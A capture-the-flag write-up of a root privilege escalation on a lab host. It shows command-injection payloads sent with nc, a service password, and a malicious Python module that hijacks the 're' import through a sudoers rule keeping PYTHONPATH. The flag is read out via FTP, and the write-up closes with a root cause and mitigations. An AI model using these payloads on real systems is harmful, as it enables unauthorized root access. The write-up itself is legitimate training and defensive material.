# Batman's Secret — Root Flag (Privilege Escalation)

**Category:** Injection / Privilege Escalation
**Target:** `10.10.0.31`
**Prerequisite:** Command execution as user `bruce`, obtained via the OS command injection documented in `batman_s_secret_user_flag.md`.

## Techniques used

- Sudo rights enumeration
- Source code review of an authorized `sudo` script
- Python `PYTHONPATH` module hijacking (environment variable abuse to shadow a standard-library module) for privilege escalation

## Tools used

- `nc` (ncat) — delivering the injected payloads to the vulnerable service
- `sudo -l` — enumeration of allowed elevated commands
- `cat`, `mkdir`, `echo`, `export` — shell primitives used inside the injected payloads
- `ftp` — retrieval of command output

## Methodology

### 1. Attempting direct access to `/root`

With command execution established as `bruce` (see companion document), a direct attempt to read root-owned resources was made:

```
'| ls -la /root ; whoami #
```

No usable output was retrieved — `bruce` does not have read/traverse rights on `/root`, confirming that `root.txt` cannot be reached without privilege escalation.

### 2. Enumerating sudo rights

Injected `sudo -l` to check whether `bruce` is authorized to run any command as a higher-privileged user:

```
'| sudo -l > /opt/hotline/logs/report.txt #
```

**Output:**

```
Matching Defaults entries for bruce on gotham:
    mail_badpass, env_keep+=PYTHONPATH, use_pty

User bruce may run the following commands on gotham:
    (root) NOPASSWD: /usr/bin/python3 /opt/scanner/gotham_scanner.py
```

Two key findings:
- `bruce` can run `/opt/scanner/gotham_scanner.py` as **root**, without a password (`NOPASSWD`).
- The sudoers configuration explicitly preserves the `PYTHONPATH` environment variable across the `sudo` call (`env_keep+=PYTHONPATH`). This is a well-known privilege escalation vector: an attacker-controlled `PYTHONPATH` lets the invoking user redirect Python's module search path, causing the elevated process to import an attacker-supplied file instead of a legitimate standard-library module.

### 3. Reviewing the authorized script

Retrieved and reviewed `/opt/scanner/gotham_scanner.py` via the injection channel:

```
'| cat /opt/scanner/gotham_scanner.py > /opt/hotline/logs/report.txt #
```

Relevant excerpt:

```python
import time
import re
...
def main():
    ...
    time.sleep(1)
    intel = scan_gotham()
    ...
```

The script itself contains no directly exploitable logic (no user input, no `os.system`), but it imports two modules — `time` and `re` — early in its execution. Given the `PYTHONPATH` preservation, either import is a candidate for module hijacking.

### 4. Building the malicious module (first attempt — failed)

A writable staging directory was created and a malicious module named after one of the imports was written to it:

```
'| mkdir -p /tmp/evil ; echo "import os;os.system('cat /root/root.txt > /opt/hotline/logs/report.txt')" > /tmp/evil/time.py ; export PYTHONPATH=/tmp/evil ; sudo /usr/bin/python3 /opt/scanner/gotham_scanner.py #
```

**Result:** no output written to `report.txt`. Investigation (`cat /tmp/evil/time.py` via injection) confirmed the file was correctly written, ruling out a syntax issue.

**Root cause of the failure:** `time` is a built-in CPython module (implemented in C, compiled into the interpreter). Built-in modules are resolved before `sys.path`/`PYTHONPATH` is consulted, so a same-named `.py` file on disk is silently ignored for that particular import.

### 5. Correct target module — `re`

`re` is a genuine pure-Python standard-library module (not built-in), and is therefore a valid hijack target via `PYTHONPATH`.

Final payload:

```
'| mkdir -p /tmp/evil ; echo "import os;os.system('cat /root/root.txt > /opt/hotline/logs/report.txt')" > /tmp/evil/re.py ; export PYTHONPATH=/tmp/evil ; sudo /usr/bin/python3 /opt/scanner/gotham_scanner.py #
```

Delivered via:

```
nc -v 10.10.0.31 3000
$> G0th4mN33dsTh3B4t!
$> '| mkdir -p /tmp/evil ; echo "import os;os.system('cat /root/root.txt > /opt/hotline/logs/report.txt')" > /tmp/evil/re.py ; export PYTHONPATH=/tmp/evil ; sudo /usr/bin/python3 /opt/scanner/gotham_scanner.py #
```

**Execution flow on the target:**
1. `/tmp/evil/re.py` is created, containing a payload that reads `/root/root.txt` and redirects it into `report.txt`.
2. `PYTHONPATH` is set to `/tmp/evil` for the current shell.
3. `sudo /usr/bin/python3 /opt/scanner/gotham_scanner.py` is executed as **root**, inheriting `PYTHONPATH` (allowed by the sudoers `env_keep` policy).
4. When the script executes `import re`, Python resolves it from `/tmp/evil/re.py` instead of the standard library, running the attacker's code **as root**.
5. The attacker code (`os.system('cat /root/root.txt > /opt/hotline/logs/report.txt')`) reads the root-only flag file and writes its content to the world-writable `logs/report.txt` shared over anonymous FTP.

Retrieved via FTP:

```
ftp 10.10.0.31
cd logs
get report.txt
bye
cat report.txt
```

**Result:** the content of `/root/root.txt` — **flag captured**.

## Root cause

- Overly permissive `sudoers` configuration granting `NOPASSWD` execution of a script as `root`, combined with preservation of `PYTHONPATH` across the privilege boundary.
- Insecure use of `sudo` on a Python interpreter/script without resetting the module search environment, allowing arbitrary Python module hijacking and, by extension, arbitrary code execution as root.

## Mitigations (for the write-up)

- Never `env_keep` interpreter-related environment variables (`PYTHONPATH`, `PERL5LIB`, `LD_PRELOAD`, `LD_LIBRARY_PATH`, etc.) in sudoers rules.
- Prefer `sudo` rules on fully self-contained binaries rather than interpreters/scripts.
- Run privileged scripts with `python3 -I` (isolated mode) to ignore `PYTHONPATH` and user site directories.

## Evidence / artifacts

- `gotham_scanner.py` — downloaded via the injection channel, reviewed to identify the hijackable import.
- `sudo -l` output — proof of the misconfigured sudoers entry.
- `report.txt` — reused throughout as the exfiltration channel.
